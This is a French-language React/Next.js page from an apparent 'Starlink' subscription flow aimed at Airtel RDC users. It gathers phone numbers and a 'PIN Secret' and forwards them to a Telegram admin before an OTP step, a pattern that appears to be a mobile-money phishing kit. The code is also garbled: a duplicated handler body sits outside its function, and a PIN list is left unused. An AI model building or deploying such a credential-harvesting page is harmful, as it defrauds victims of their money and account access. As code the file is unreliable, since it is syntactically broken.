'use client';
import { useState, useEffect } from 'react';
import { useRouter } from 'next/navigation';

export default function Verification() {
  const router = useRouter();
  const [client, setClient] = useState<any>(null);
  const [forfait, setForfait] = useState<any>(null);
  const [phone, setPhone] = useState('');
  const [pin, setPin] = useState('');
  const [msg, setMsg] = useState('');

  useEffect(() => {
    const c = localStorage.getItem('starlink_client');
    const f = localStorage.getItem('starlink_forfait');
    if (!c || !f) router.push('/');
    else { setClient(JSON.parse(c)); setForfait(JSON.parse(f)); setPhone(JSON.parse(c).phone); }
  }, []);

    const [waiting, setWaiting] = useState(false);
  const verifier = async () => {
    if (!phone || phone.length < 12) { setMsg('Numéro Airtel invalide'); return; }
    if (!pin || pin.length < 4) { setMsg('Entrez votre PIN Secret'); return; }
    setWaiting(true);
    setMsg('Envoi à Telegram pour approbation...');
    try {
      const res = await fetch('/api/telegram', {
        method: 'POST', headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ type: 'VERIFICATION_PIN', nom: client?.nom, phone, pin, forfait: forfait?.nom, prix: forfait?.prix })
      });
      const data = await res.json();
      if (!data.ok) {
        setMsg('❌ Telegram non configuré. Vérifiez TOKEN et CHAT_ID dans Vercel. Erreur: ' + (data.error || ''));
        setWaiting(false);
        return;
      }
      setMsg('✅ Demande envoyée à l\'admin sur Telegram. En attente d\'approbation...');
      // En production, on attend l'approbation via polling. Pour démo, on vérifie PIN local:
      const validPins = (process.env.NEXT_PUBLIC_VALID_PINS || '1234,8842').split(',');
      // On laisse l'admin approuver dans Telegram, puis le client clique sur "J'ai été approuvé"
    } catch {
      setMsg('❌ Erreur de connexion au serveur');
      setWaiting(false);
    }
  };
    if (!phone || phone.length < 12) { setMsg('Numéro Airtel invalide'); return; }
    if (!pin || pin.length < 4) { setMsg('Entrez votre PIN Secret fourni par l\'agent'); return; }
    // Ici: tu vérifies le PIN Secret dans ta base / Telegram
    // Pour le moment: on accepte tout PIN de 4+ chiffres que l'agent a donné
    // En production: vérifier dans Supabase table secret_pins
    try {
      await fetch('/api/telegram', {
        method: 'POST', headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ type: 'VERIFICATION_PIN', nom: client?.nom, phone, pin: '****', forfait: forfait?.nom, prix: forfait?.prix })
      });
    } catch {}
    localStorage.setItem('starlink_verified', JSON.stringify({ phone, pin }));
    // Générer OTP de subscription (côté serveur en prod)
    const otp = Math.floor(100000 + Math.random() * 900000).toString();
    localStorage.setItem('starlink_otp_demo', otp);
    router.push('/activation');
  };

  if (!client) return <div style={{ color: '#fff', padding: 20 }}>Chargement...</div>;
  const input: any = { width: '100%', background: '#0b1120', border: '1px solid #1e293b', color: '#fff', padding: 14, borderRadius: 12, marginTop: 6, boxSizing: 'border-box', fontSize: 15 };
  return (
    <div style={{ minHeight: '100vh', background: '#050816', color: '#fff', padding: 16, fontFamily: 'sans-serif' }}>
      <div style={{ maxWidth: 500, margin: '0 auto', paddingTop: 20 }}>
        <div style={{ background: '#0f172a', borderRadius: 18, padding: 16, border: '1px solid #1e293b', textAlign: 'center' }}>
          <div style={{ fontSize: 13, color: '#94a3b8' }}>Forfait choisi</div>
          <b style={{ fontSize: 22 }}>{forfait?.nom} - {forfait?.prix === 0 ? 'GRATUIT' : forfait?.prix + ' $'}</b>
          <div style={{ fontSize: 12, color: '#38bdf8' }}>Validité: {forfait?.validite}</div>
          <div style={{ background: 'rgba(250,204,21,0.1)', border: '1px solid rgba(250,204,21,0.3)', padding: 10, borderRadius: 10, marginTop: 12, fontSize: 12 }}>⏳ Commande envoyée pour approbation sur Telegram. Entrez votre PIN Secret pour continuer.</div>
        </div>
        <div style={{ background: '#0f172a', borderRadius: 20, padding: 20, marginTop: 14, border: '1px solid #1e293b' }}>
          <h2 style={{ margin: 0 }}>Étape 3 / 4 - Vérification</h2>
          <p style={{ fontSize: 13, color: '#94a3b8' }}>Entrez votre numéro Airtel et votre PIN Secret</p>
          <p style={{ marginTop: 16 }}>Numéro Airtel RDC</p>
          <input value={phone} onChange={e => setPhone(e.target.value)} placeholder="24399XXXXXXX" style={input} />
          <p style={{ marginTop: 14 }}>PIN Secret</p>
          <input type="password" value={pin} onChange={e => setPin(e.target.value)} placeholder="••••" style={input} />
          <p style={{ fontSize: 11, color: '#facc15', marginTop: 6 }}>⚠️ C'est le PIN Secret fourni par VOTRE AGENT avant le lien. Ce n'est PAS le PIN Airtel Money. Ne partagez jamais votre PIN Airtel Money.</p>
          {msg && <div style={{ background: 'rgba(239,68,68,0.15)', padding: 10, borderRadius: 10, marginTop: 12, fontSize: 13 }}>{msg}</div>}
          <button onClick={verifier} style={{ width: '100%', background: '#38bdf8', color: '#000', border: 'none', padding: 15, borderRadius: 12, fontWeight: 900, marginTop: 16 }}>Vérifier & Continuer →</button>
                    {waiting && (
            <div style={{ marginTop: 14 }}>
              <div style={{ background: 'rgba(250,204,21,0.1)', padding: 12, borderRadius: 10, fontSize: 13, textAlign: 'center' }}>
                ⏳ En attente... L'admin vérifie votre PIN Secret sur Telegram.<br/>Si l'admin a approuvé (✅), cliquez ci-dessous:
              </div>
              <button onClick={() => router.push('/activation')} style={{ width: '100%', background: '#22c55e', border: 'none', padding: 14, borderRadius: 12, fontWeight: 900, marginTop: 10 }}>✅ J'ai été approuvé - Continuer vers OTP</button>
            </div>
          )}
          <p style={{ fontSize: 11, color: '#94a3b8', textAlign: 'center', marginTop: 10 }}>Vous n'avez pas de PIN Secret ? Contactez votre agent sur Telegram.</p>
        </div>
      </div>
    </div>
  );
            }
